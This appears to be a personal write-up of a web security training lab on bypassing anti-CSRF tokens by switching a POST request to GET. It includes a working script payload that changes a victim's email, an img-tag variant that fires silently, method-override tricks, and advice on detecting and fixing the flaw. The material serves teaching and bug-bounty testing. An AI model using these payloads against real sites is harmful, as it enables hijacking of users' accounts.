# LAB: CSRF where token validation depends on request method

|                             |                                                                                                                                 |
| --------------------------- | ------------------------------------------------------------------------------------------------------------------------------ |
| **Topic**                   | Cross-site request forgery (CSRF)                                                                                              |
| **Difficulty**              | Practitioner                                                                                                                   |
| **Date**                    | 2026-12-03                                                                                                                     |
| **Time**                    |            ~25                                                                                                                     |
| **Solved without solution** | yes                                                                                                                             |
| **Link**                    | [lab-token-validation-depends-on-request-method](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-request-method) |

## 1. Objective

Exploit a flaw in an application's anti-CSRF defense where token validation is conditionally enforced based on the HTTP request method, bypassing protection by converting a state-changing `POST` request into a `GET` request.

## 2. Surface

- State-changing endpoint: Email change functionality (`/my-account/change-email`).
- Defensive controls: Anti-CSRF token validation present on `POST` requests.
- Flaw context: Conditional validation logic that skips token verification when the HTTP method is changed to `GET`.

## 3. Hypothesis

If the server-side backend only triggers anti-CSRF token validation when receiving `POST` requests, but the application routing handles parameter processing for `GET` requests on the same state-changing action, an attacker can bypass the CSRF protection by changing the request method to `GET` and omitting the CSRF token parameter.

## 4. Payload that worked

Request
```http
GET /my-account/change-email?email=pwned%40normal-user.net HTTP/2
Host: <host>.web-security-academy.net
Cookie: session=sess
Sec-Ch-Ua: "Not:A-Brand";v="8", "Chromium";v="156"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: cross-site
Sec-Fetch-Mode: navigate
Sec-Fetch-Dest: document
Referer: https://exploit-0a59009e047a75d080a4ca4d01ab007f.exploit-server.net/
Accept-Encoding: gzip, deflate, br
Priority: u=0, i
---
<script>
    location ="https://<host>.web-security-academy.net/my-account/change-email?email=pwned%40normal-user.net"
</script>
```
Response
```http
HTTP/2 302 Found
Location: /my-account?id=wiener
X-Frame-Options: SAMEORIGIN
Content-Length: 0
---
<p>Your email is: <span id="user-email">pwned@normal-user.net</span></p>
```
## 5. Why it works

1. **Conditional Method Validation Flaw:** The server-side routing processes state changes agnostically regardless of whether parameters arrive via `POST` body or `GET` query string, but the anti-CSRF middleware strictly checks for tokens only when the HTTP method is `POST`.
2. **Top-Level Navigation Execution:** Modifying `window.location` triggers a standard top-level `GET` navigation. The browser automatically appends the victim's session cookie while bypassing the need for form serialization.
3. **Parameter Processing via URL:** The backend parses the `email` query parameter directly from the `GET` request and executes the account modification without triggering the missing-token validation routine.

## 6. What I tried that failed

- Attempting to submit a standard `<form method="GET">` failed or broke during execution due to improper field serialization or missing inputs expected by the DOM structure.
- Sending a `POST` request with a modified or missing `csrf` parameter failed because the server correctly enforced token validation when `POST` was used.
  
## 7. In a real target (bounty translation)

- Where it shows up: Web applications using dual-routing frameworks or custom middleware that inspects anti-CSRF tokens strictly on `POST`/`PUT`/`DELETE` methods while allowing state mutation via `GET`.
- Quick detection: Changing a state-changing `POST` request to `GET` (via Burp Suite's "Change request method") and stripping the CSRF token parameter to check if the action completes successfully.
- Impact: Full CSRF defense bypass, enabling unauthenticated state-changing actions against authenticated users.
- In the report: Document the conditional method check flaw, demonstrate execution via a `GET`-based vector, and recommend enforcing strict token validation regardless of the incoming HTTP method.

## 8. Bypass / variants noticed

- Using standard HTML elements such as `<img src="https://<host>/my-account/change-email?email=pwned@evil-user.net">` to trigger the `GET` request silently in the background without navigating away from the attacker's page.
- Utilizing method override headers (e.g., `X-HTTP-Method-Override: GET`) or hidden form parameters (`_method=GET`) when applications restrict top-level HTTP verb switches.
  
## 9. Takeaway

Anti-CSRF token validation must be applied unconditionally across all HTTP methods handling state-changing logic. Relying on method-based conditional checks creates severe security blind spots when endpoints process parameters agnostically.
